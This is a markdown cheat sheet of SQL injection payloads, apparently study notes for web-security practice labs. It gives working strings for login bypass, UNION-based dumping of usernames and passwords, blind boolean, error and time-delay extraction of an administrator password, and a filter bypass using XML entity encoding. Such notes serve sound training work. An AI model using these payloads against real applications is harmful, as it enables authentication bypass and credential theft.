# SQL injection

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Retrieval of hidden data (WHERE clause) | `GET /filter?category=Gifts` | `Gifts'+OR+1=1--` | Comment kills the `AND released=1` check, so unreleased products show |
| Login bypass | login username field | username `administrator'--` | `'--` comments out the password check in the WHERE clause |
| Query DB type and version (Oracle) | `category` filter | `'+UNION+SELECT+banner,NULL+FROM+v$version--` | Oracle needs `FROM dual`/`v$version`; banner reveals version |
| Query DB type and version (MySQL/MSSQL) | `category` filter | `'+UNION+SELECT+@@version,NULL#` | `@@version` + `#` comment (MySQL); confirms DBMS |
| Listing DB contents, non-Oracle | `category` filter | `'UNION SELECT table_name,NULL FROM information_schema.tables--` then `column_name ... WHERE table_name='users_xxx'--` then dump | `information_schema` maps randomised table/column names |
| Listing DB contents, Oracle | `category` filter | `'UNION SELECT table_name,NULL FROM all_tables--` then `all_tab_columns WHERE table_name='USERS_XXX'--` | Oracle equivalent; names are UPPERCASE |
| UNION: number of columns | `category` filter | `'+ORDER+BY+3--` (increment to error) or `'+UNION+SELECT+NULL,NULL--` | Column count must match before data can be unioned |
| UNION: finding a text column | `category` filter | `'+UNION+SELECT+NULL,'a',NULL--` (cycle the `'a'`) | Identifies which column can hold a string for output |
| UNION: data from other tables | `category` filter | `'+UNION+SELECT+username,password+FROM+users--` | Two text columns → dump creds directly |
| UNION: multiple values in one column | `category` filter | `'+UNION+SELECT+NULL,username\|\|'~'\|\|password+FROM+users--` | Only one usable column → concatenate with `\|\|` |
| Blind with conditional responses | `TrackingId` cookie; `Welcome back` on true | `' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a` (Intruder) | Boolean oracle leaks one char at a time; find length first with `LENGTH(password)>n` |
| Blind with conditional errors | `TrackingId` cookie, no visible diff | `'\|\|(SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')\|\|'` (Oracle) | True → divide-by-zero error; error vs no-error is the oracle |
| Visible error-based | `TrackingId` cookie, verbose errors | `' AND CAST((SELECT password FROM users LIMIT 1) AS int)=1--` | Type-cast error message prints the queried value directly |
| Blind with time delays + info retrieval | `TrackingId` cookie | `'%3BSELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)>'m') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users--` | Response time is the oracle; binary-search chars with `pg_sleep` |
| Filter bypass via XML encoding | `POST /product/stock`, `storeId` in XML | HTML-entity-encode `UNION SELECT username\|\|'~'\|\|password FROM users` (e.g. `&#x55;...`) inside `<storeId>` | WAF sees entities, XML parser decodes before the query runs |

## Notes

- Confirm injectable: add a single `'` and watch for an error.
- Column count: `ORDER BY n` until error, or add `NULL`s until no error. `NULL` is type-agnostic.
- Golden rule: don't guess the schema, enumerate it (`information_schema`, or `all_tables` on Oracle).
- Order of attack when blind: boolean > error > time-based > OOB, by reliability/speed.
